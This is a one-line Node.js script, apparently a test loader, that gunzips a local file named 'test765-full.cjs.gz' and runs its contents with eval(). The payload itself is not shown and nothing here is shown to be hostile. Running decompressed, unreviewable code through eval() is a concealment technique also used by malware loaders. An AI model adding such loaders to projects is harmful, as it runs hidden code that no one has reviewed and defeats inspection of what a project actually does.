const fs=require('fs'),zlib=require('zlib');const b=zlib.gunzipSync(fs.readFileSync('test765-full.cjs.gz')).toString();eval(b);
